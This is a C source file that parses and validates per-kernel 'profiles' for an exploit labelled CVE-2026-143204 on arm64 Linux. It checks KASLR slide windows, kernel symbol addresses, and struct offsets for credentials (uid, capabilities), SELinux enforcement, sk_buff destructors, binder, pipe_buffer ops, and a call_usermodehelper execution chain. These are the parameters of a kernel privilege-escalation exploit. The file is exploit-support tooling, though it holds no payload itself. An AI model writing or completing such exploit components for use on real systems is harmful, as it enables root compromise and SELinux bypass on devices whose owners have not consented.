// SPDX-License-Identifier: GPL-2.0-only
/*
 * CVE-2026-143204 runtime kernel profile loader (flat JSON object).
 * See profile.h for the key list.
 */
#include "profile.h"

#include <errno.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/utsname.h>
#include <unistd.h>

struct pj_num {
    const char *key;
    size_t off;
    unsigned int width;
    int required;
};

struct pj_str {
    const char *key;
    size_t off;
    size_t cap;
};

#define PJ_NUM(k, f, w) { k, offsetof(struct cve143204_profile, f), w, 1 }
#define PJ_NUM_OPT(k, f, w) \
    { k, offsetof(struct cve143204_profile, f), w, 0 }
#define PJ_STR(k, f)                                                    \
    {                                                                   \
        k, offsetof(struct cve143204_profile, f),                       \
            sizeof(((struct cve143204_profile *)0)->f)                  \
    }

static const struct pj_num pj_nums[] = {
    PJ_NUM("format", format, 4),
    PJ_NUM("verified", verified, 4),
    PJ_NUM("page_size", page_size, 4),

    PJ_NUM("slide_align", slide_align, 8),
    PJ_NUM("slide_min", slide_min, 8),
    PJ_NUM("slide_max", slide_max, 8),

    PJ_NUM("sym_anon_pipe_buf_ops", sym_anon_pipe_buf_ops, 8),
    PJ_NUM("sym_sock_ofree", sym_sock_ofree, 8),
    PJ_NUM("sym_selinux_state", sym_selinux_state, 8),
    PJ_NUM("sym_module_notify_list", sym_module_notify_list, 8),
    PJ_NUM("sym_tracepoint_sys_exit", sym_tracepoint_sys_exit, 8),

    PJ_NUM("heap_va_min", heap_va_min, 8),
    PJ_NUM("heap_va_max", heap_va_max, 8),

    PJ_NUM("cred_uid_off", cred_uid_off, 4),
    PJ_NUM("cred_euid_off", cred_euid_off, 4),
    PJ_NUM("cred_securebits_off", cred_securebits_off, 4),
    PJ_NUM("cred_cap_effective_off", cred_cap_effective_off, 4),
    PJ_NUM("cred_cap_bset_off", cred_cap_bset_off, 4),

    PJ_NUM("selinux_enforcing_off", selinux_enforcing_off, 4),

    PJ_NUM("sk_omem_alloc_off", sk_omem_alloc_off, 4),
    PJ_NUM("tcp_ooo_queue_off", tcp_ooo_queue_off, 4),

    PJ_NUM("tracepoint_funcs_off", tracepoint_funcs_off, 4),
    PJ_NUM("module_notify_head_off", module_notify_head_off, 4),

    PJ_NUM("phle_kobj_delta", phle_kobj_delta, 4),

    PJ_NUM("txopt_size", txopt_size, 4),

    PJ_NUM("skb_sk_off", skb_sk_off, 4),
    PJ_NUM("skb_destructor_off", skb_destructor_off, 4),
    PJ_NUM("skb_fclone_byte_off", skb_fclone_byte_off, 4),
    PJ_NUM("skb_truesize_off", skb_truesize_off, 4),
    PJ_NUM("skb_users_off", skb_users_off, 4),

    PJ_NUM("fclones_skb2_off", fclones_skb2_off, 4),
    PJ_NUM("fclones_ref_off", fclones_ref_off, 4),

    PJ_NUM("binder_pid_off", binder_pid_off, 4),
    PJ_NUM("binder_cred_off", binder_cred_off, 4),
    PJ_NUM("binder_self_off", binder_self_off, 4),
    PJ_NUM("binder_obj_align", binder_obj_align, 4),

    PJ_NUM("pipe_buffer_size", pipe_buffer_size, 4),
    PJ_NUM("pipe_buffer_ops_off", pipe_buffer_ops_off, 4),

    /* Optional 6.18.21 UMH chain fields. */
    PJ_NUM_OPT("sym_user_page_pipe_buf_ops", sym_user_page_pipe_buf_ops, 8),
    PJ_NUM_OPT("sym_sock_rmem_free", sym_sock_rmem_free, 8),
    PJ_NUM_OPT("sym_sock_wfree", sym_sock_wfree, 8),
    PJ_NUM_OPT("sym_sock_def_wakeup", sym_sock_def_wakeup, 8),
    PJ_NUM_OPT("sym_aio_poll_wake", sym_aio_poll_wake, 8),
    PJ_NUM_OPT("sym_call_usermodehelper_exec_work",
               sym_call_usermodehelper_exec_work, 8),
    PJ_NUM_OPT("leak_use_vmsplice", leak_use_vmsplice, 4),
    PJ_NUM_OPT("struct_page_size", struct_page_size, 4),
    PJ_NUM_OPT("vmemmap_start", vmemmap_start, 8),
    PJ_NUM_OPT("vmemmap_end", vmemmap_end, 8),
    PJ_NUM_OPT("page_offset", page_offset, 8),
    PJ_NUM_OPT("sk_rmem_alloc_off", sk_rmem_alloc_off, 4),
    PJ_NUM_OPT("sk_wmem_alloc_off", sk_wmem_alloc_off, 4),
    PJ_NUM_OPT("sk_flags_off", sk_flags_off, 4),
    PJ_NUM_OPT("sk_wq_off", sk_wq_off, 4),
    PJ_NUM_OPT("sk_write_space_off", sk_write_space_off, 4),
    PJ_NUM_OPT("skb_refdst_off", skb_refdst_off, 4),
    PJ_NUM_OPT("skb_nfct_off", skb_nfct_off, 4),
    PJ_NUM_OPT("skb_active_extensions_off", skb_active_extensions_off, 4),
    PJ_NUM_OPT("skb_head_off", skb_head_off, 4),
    PJ_NUM_OPT("socket_wq_head_off", socket_wq_head_off, 4),
    PJ_NUM_OPT("wait_func_off", wait_func_off, 4),
    PJ_NUM_OPT("wait_entry_off", wait_entry_off, 4),
    PJ_NUM_OPT("poll_work_sched_back", poll_work_sched_back, 4),
    PJ_NUM_OPT("poll_work_delta", poll_work_delta, 4),
    PJ_NUM_OPT("work_func_off", work_func_off, 4),
    PJ_NUM_OPT("sub_complete_off", sub_complete_off, 4),
    PJ_NUM_OPT("sub_path_off", sub_path_off, 4),
    PJ_NUM_OPT("sub_argv_off", sub_argv_off, 4),
    PJ_NUM_OPT("sub_envp_off", sub_envp_off, 4),
    PJ_NUM_OPT("sub_wait_off", sub_wait_off, 4),
    PJ_NUM_OPT("completion_task_list_off", completion_task_list_off, 4),
};

static const struct pj_str pj_strs[] = {
    PJ_STR("cve", cve),
    PJ_STR("release", release),
    PJ_STR("arch", arch),
    PJ_STR("label", label),
};

static void pj_err(char *err, size_t cap, const char *fmt, ...)
{
    va_list ap;

    if (!err || !cap)
        return;
    va_start(ap, fmt);
    vsnprintf(err, cap, fmt, ap);
    va_end(ap);
}

static const char *pj_skip_ws(const char *s, const char *end)
{
    while (s < end && (*s == ' ' || *s == '\t' || *s == '\r' || *s == '\n'))
        s++;
    return s;
}

static int pj_hex4(const char *s, const char *end, unsigned *out)
{
    unsigned v = 0;
    int i;

    if (end - s < 4)
        return -1;
    for (i = 0; i < 4; i++) {
        char c = s[i];

        v <<= 4;
        if (c >= '0' && c <= '9')
            v |= (unsigned)(c - '0');
        else if (c >= 'a' && c <= 'f')
            v |= (unsigned)(c - 'a' + 10);
        else if (c >= 'A' && c <= 'F')
            v |= (unsigned)(c - 'A' + 10);
        else
            return -1;
    }
    *out = v;
    return 0;
}

static int pj_string(const char **pp, const char *end, char *out, size_t cap)
{
    const char *s = *pp;
    size_t used = 0;

    if (s >= end || *s != '"')
        return -1;
    s++;
    while (s < end && *s != '"') {
        unsigned char c = (unsigned char)*s++;
        unsigned v;

        if (c == '\\') {
            if (s >= end)
                return -1;
            c = (unsigned char)*s++;
            if (c == 'u') {
                if (pj_hex4(s, end, &v) != 0)
                    return -1;
                s += 4;
                c = v < 0x80 ? (unsigned char)v : (unsigned char)'?';
            } else if (c == 'n') {
                c = '\n';
            } else if (c == 't') {
                c = '\t';
            } else if (c == 'r') {
                c = '\r';
            } else if (c != '"' && c != '\\' && c != '/') {
                return -1;
            }
        }
        if (used + 1 >= cap)
            return -1;
        out[used++] = (char)c;
    }
    if (s >= end || *s != '"')
        return -1;
    s++;
    out[used] = 0;
    *pp = s;
    return 0;
}

static int pj_token(const char **pp, const char *end, char *out, size_t cap)
{
    const char *s = *pp;
    size_t used = 0;

    while (s < end && *s != ',' && *s != '}' && *s != ']' && *s != ' ' &&
           *s != '\t' && *s != '\r' && *s != '\n') {
        if (used + 1 >= cap)
            return -1;
        out[used++] = *s++;
    }
    out[used] = 0;
    if (!used)
        return -1;
    *pp = s;
    return 0;
}

static int pj_apply_num(struct cve143204_profile *p, const char *key,
                        const char *val, char *err, size_t errlen)
{
    size_t i;

    for (i = 0; i < sizeof(pj_nums) / sizeof(pj_nums[0]); i++) {
        char *endp = NULL;
        unsigned long long v;

        if (strcmp(key, pj_nums[i].key))
            continue;
        if (!val[0] || val[0] == '-') {
            pj_err(err, errlen, "bad number for %s", key);
            return -1;
        }
        errno = 0;
        v = strtoull(val, &endp, 0);
        if (errno != 0 || !endp || *endp != 0 || endp == val) {
            pj_err(err, errlen, "bad number for %s", key);
            return -1;
        }
        if (pj_nums[i].width == 4) {
            unsigned int u = (unsigned int)v;

            if (v > 0xffffffffULL || u != v) {
                pj_err(err, errlen, "number out of range for %s", key);
                return -1;
            }
            memcpy((char *)p + pj_nums[i].off, &u, sizeof(u));
        } else {
            memcpy((char *)p + pj_nums[i].off, &v, sizeof(v));
        }
        return 0;
    }
    return 1; /* unknown key */
}

static int pj_apply_str(struct cve143204_profile *p, const char *key,
                        const char *val, char *err, size_t errlen)
{
    size_t i;

    if (!strcmp(key, "chain")) {
        if (strlen(val) + 1 > sizeof(p->chain)) {
            pj_err(err, errlen, "value too long for %s", key);
            return -1;
        }
        snprintf(p->chain, sizeof(p->chain), "%s", val);
        return 0;
    }
    for (i = 0; i < sizeof(pj_strs) / sizeof(pj_strs[0]); i++) {
        if (strcmp(key, pj_strs[i].key))
            continue;
        if (strlen(val) + 1 > pj_strs[i].cap) {
            pj_err(err, errlen, "value too long for %s", key);
            return -1;
        }
        snprintf((char *)p + pj_strs[i].off, pj_strs[i].cap, "%s", val);
        return 0;
    }
    /* Addresses may be emitted as hex strings. */
    return pj_apply_num(p, key, val, err, errlen);
}

static int profile_parse(const char *buf, size_t len,
                         struct cve143204_profile *p, char *err,
                         size_t errlen)
{
    const char *s = buf, *end = buf + len;

    memset(p, 0xff, sizeof(*p));
    memset(p->cve, 0, sizeof(p->cve));
    memset(p->release, 0, sizeof(p->release));
    memset(p->arch, 0, sizeof(p->arch));
    memset(p->label, 0, sizeof(p->label));
    memset(p->chain, 0, sizeof(p->chain));

    s = pj_skip_ws(s, end);
    if (s >= end || *s != '{') {
        pj_err(err, errlen, "profile is not a JSON object");
        return -1;
    }
    s++;
    for (;;) {
        char key[96], val[512];
        int rc, is_str;

        s = pj_skip_ws(s, end);
        if (s >= end) {
            pj_err(err, errlen, "unterminated profile object");
            return -1;
        }
        if (*s == '}') {
            s++;
            break;
        }
        if (pj_string(&s, end, key, sizeof(key)) != 0) {
            pj_err(err, errlen, "bad profile key");
            return -1;
        }
        s = pj_skip_ws(s, end);
        if (s >= end || *s != ':') {
            pj_err(err, errlen, "missing ':' after %s", key);
            return -1;
        }
        s = pj_skip_ws(s + 1, end);
        is_str = s < end && *s == '"';
        if (is_str) {
            if (pj_string(&s, end, val, sizeof(val)) != 0) {
                pj_err(err, errlen, "bad string value for %s", key);
                return -1;
            }
            rc = pj_apply_str(p, key, val, err, errlen);
        } else {
            if (pj_token(&s, end, val, sizeof(val)) != 0) {
                pj_err(err, errlen, "bad value for %s", key);
                return -1;
            }
            rc = pj_apply_num(p, key, val, err, errlen);
            if (rc == 1)
                rc = pj_apply_str(p, key, val, err, errlen);
            if (rc == 1)
                rc = 0; /* unknown key (metadata): ignore */
        }
        if (rc < 0)
            return -1;
        s = pj_skip_ws(s, end);
        if (s < end && *s == ',') {
            s++;
            continue;
        }
        if (s < end && *s == '}') {
            s++;
            break;
        }
        pj_err(err, errlen, "expected ',' or '}' after %s", key);
        return -1;
    }
    s = pj_skip_ws(s, end);
    if (s != end) {
        pj_err(err, errlen, "trailing data after profile object");
        return -1;
    }
    return 0;
}

static int profile_field_isset(const char *base, const struct pj_num *f)
{
    if (f->width == 4) {
        unsigned int v;

        memcpy(&v, base + f->off, sizeof(v));
        return v != 0xffffffffu;
    } else {
        unsigned long long v;

        memcpy(&v, base + f->off, sizeof(v));
        return v != ~0ULL;
    }
}

static int profile_validate(struct cve143204_profile *p, char *err,
                            size_t errlen)
{
    size_t i;

    for (i = 0; i < sizeof(pj_nums) / sizeof(pj_nums[0]); i++) {
        if (pj_nums[i].required &&
            !profile_field_isset((const char *)p, &pj_nums[i])) {
            pj_err(err, errlen, "missing profile key: %s", pj_nums[i].key);
            return -1;
        }
    }
    for (i = 0; i < sizeof(pj_strs) / sizeof(pj_strs[0]); i++) {
        const char *v = (const char *)p + pj_strs[i].off;

        if (!v[0]) {
            pj_err(err, errlen, "missing profile key: %s", pj_strs[i].key);
            return -1;
        }
    }
    if (p->format != 1) {
        pj_err(err, errlen, "unsupported profile format %u", p->format);
        return -1;
    }
    if (strcmp(p->cve, "CVE-2026-143204")) {
        pj_err(err, errlen, "profile cve mismatch: %s", p->cve);
        return -1;
    }
    if (strcmp(p->arch, "aarch64") && strcmp(p->arch, "arm64")) {
        pj_err(err, errlen, "unsupported profile arch: %s", p->arch);
        return -1;
    }
    if (p->page_size < 4096 || (p->page_size & (p->page_size - 1))) {
        pj_err(err, errlen, "bad page_size %u", p->page_size);
        return -1;
    }
    if (p->slide_align == 0 || (p->slide_align & (p->slide_align - 1)) ||
        p->slide_min >= p->slide_max ||
        (p->slide_min & (p->slide_align - 1)) ||
        (p->slide_max & (p->slide_align - 1))) {
        pj_err(err, errlen, "inconsistent slide window");
        return -1;
    }
    if (p->heap_va_min >= p->heap_va_max) {
        pj_err(err, errlen, "inconsistent heap_va window");
        return -1;
    }
    if (p->skb_users_off != p->skb_truesize_off + 4) {
        pj_err(err, errlen, "skb_users_off must equal skb_truesize_off+4");
        return -1;
    }
    if (p->fclones_skb2_off < p->txopt_size ||
        p->fclones_ref_off <= p->fclones_skb2_off) {
        pj_err(err, errlen, "bad fclones offsets");
        return -1;
    }
    if (p->binder_obj_align == 0 ||
        (p->binder_obj_align & (p->binder_obj_align - 1))) {
        pj_err(err, errlen, "bad binder_obj_align %u",
               p->binder_obj_align);
        return -1;
    }
    if (p->pipe_buffer_size == 0 || p->pipe_buffer_ops_off + 8 >
                                        p->pipe_buffer_size) {
        pj_err(err, errlen, "bad pipe_buffer geometry");
        return -1;
    }
    if (p->chain[0] && strcmp(p->chain, "txopt-sock-ofree") &&
        strcmp(p->chain, "umh-61821")) {
        pj_err(err, errlen, "unsupported profile chain: %s", p->chain);
        return -1;
    }
    if (!strcmp(p->chain, "umh-61821")) {
        for (i = 0; i < sizeof(pj_nums) / sizeof(pj_nums[0]); i++) {
            if (!pj_nums[i].required &&
                !profile_field_isset((const char *)p, &pj_nums[i])) {
                pj_err(err, errlen, "missing profile key: %s",
                       pj_nums[i].key);
                return -1;
            }
        }
        if (!p->leak_use_vmsplice || p->struct_page_size < 32 ||
            (p->struct_page_size & (p->struct_page_size - 1)) ||
            p->vmemmap_start >= p->vmemmap_end || !p->page_offset ||
            !p->sym_user_page_pipe_buf_ops || !p->sym_sock_rmem_free ||
            !p->sym_sock_wfree || !p->sym_sock_def_wakeup ||
            !p->sym_aio_poll_wake || !p->sym_call_usermodehelper_exec_work) {
            pj_err(err, errlen, "bad umh-61821 symbols or page geometry");
            return -1;
        }
        if (p->sk_rmem_alloc_off >= p->sk_write_space_off + 8 ||
            p->sk_wq_off >= p->sk_write_space_off + 8 ||
            p->skb_users_off + 4 >
                p->fclones_ref_off - p->fclones_skb2_off ||
            p->skb_active_extensions_off >=
                p->fclones_ref_off - p->fclones_skb2_off ||
            p->skb_fclone_byte_off >=
                p->fclones_ref_off - p->fclones_skb2_off ||
            p->poll_work_delta + p->sub_wait_off + 4 > p->page_size ||
            p->wait_entry_off + 16 > p->poll_work_delta ||
            p->completion_task_list_off + 16 > p->page_size ||
            p->sub_complete_off + 8 > p->sub_wait_off ||
            p->sub_wait_off + 8 > p->page_size) {
            pj_err(err, errlen, "bad umh-61821 layout offsets");
            return -1;
        }
    }
    return 0;
}

int cve143204_profile_load(const char *path, struct cve143204_profile *p,
                           char *err, size_t errlen)
{
    FILE *f;
    char *buf;
    size_t n;
    int rc;

    f = fopen(path, "rb");
    if (!f) {
        pj_err(err, errlen, "cannot open %s: %s", path, strerror(errno));
        return -1;
    }
    buf = malloc(64 * 1024 + 1);
    if (!buf) {
        fclose(f);
        pj_err(err, errlen, "out of memory reading %s", path);
        return -1;
    }
    n = fread(buf, 1, 64 * 1024, f);
    if (ferror(f)) {
        pj_err(err, errlen, "cannot read %s", path);
        fclose(f);
        free(buf);
        return -1;
    }
    if (!feof(f)) {
        pj_err(err, errlen, "profile %s is too large", path);
        fclose(f);
        free(buf);
        return -1;
    }
    fclose(f);
    buf[n] = 0;
    rc = profile_parse(buf, n, p, err, errlen);
    free(buf);
    if (rc == 0)
        rc = profile_validate(p, err, errlen);
    return rc;
}

int cve143204_profile_check_runtime(const struct cve143204_profile *p,
                                    char *err, size_t errlen)
{
    struct utsname u;
    int arch_ok;

    if (uname(&u) != 0) {
        pj_err(err, errlen, "uname failed");
        return -1;
    }
    if (strcmp(u.release, p->release)) {
        pj_err(err, errlen, "profile release %s does not match running %s",
               p->release, u.release);
        return -1;
    }
    arch_ok = !strcmp(u.machine, p->arch) ||
              ((!strcmp(p->arch, "arm64") || !strcmp(p->arch, "aarch64")) &&
               (!strcmp(u.machine, "arm64") || !strcmp(u.machine, "aarch64")));
    if (!arch_ok) {
        pj_err(err, errlen, "profile arch %s does not match machine %s",
               p->arch, u.machine);
        return -1;
    }
    if ((long)sysconf(_SC_PAGESIZE) != (long)p->page_size) {
        pj_err(err, errlen, "profile page_size %u does not match %ld",
               p->page_size, sysconf(_SC_PAGESIZE));
        return -1;
    }
    return 0;
}
